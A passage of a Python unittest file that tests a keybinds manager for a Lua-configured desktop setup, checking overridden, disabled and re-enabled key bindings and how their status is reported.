            old_action="hl.dsp.window.cycle_next()")
        self.assertFalse(res["success"], res)
        self.assertIn("o.bind_toggle", res["error"])
        with open(self.path, encoding="utf-8") as f:
            self.assertEqual("", f.read())

    def test_a_renamed_in_place_override_keeps_modified_status_and_reset(self):
        self._write_region(
            "global",
            self.GLOBAL_LUA
            + 'o.bind("SUPER + SHIFT + A", "Cycle windows", hl.dsp.window.cycle_next())\n')
        with open(self.path, "w", encoding="utf-8") as f:
            f.write('hl.unbind("SUPER + SHIFT + A")\n'
                    'o.bind("SUPER + SHIFT + A", "My cycle", hl.dsp.window.cycle_next())\n')
        rows = {(r["key"], r["description"]): r
                for r in keybinds_manager.build_complete_model()["active"]}
        row = rows[("SUPER + SHIFT + A", "My cycle")]
        self.assertEqual("modified", row["status"])
        self.assertTrue(row["can_reset"])

    def test_region_default_can_be_disabled_and_enabled_like_any_other(self):
        with open(self.path, "w", encoding="utf-8") as f:
            f.write("")
        res = keybinds_manager.disable_keybinding(
            "SUPER + SHIFT + Y", "YouTube", '{ webapp = "https://youtube.com/" }')
        self.assertTrue(res["success"], res)
        with open(self.path, encoding="utf-8") as f:
            self.assertIn('hl.unbind("SUPER + SHIFT + Y")', f.read())
        res = keybinds_manager.enable_keybinding("SUPER + SHIFT + Y")
        self.assertTrue(res["success"], res)
        with open(self.path, encoding="utf-8") as f:
            self.assertNotIn("hl.unbind", f.read())


if __name__ == "__main__":
    unittest.main()
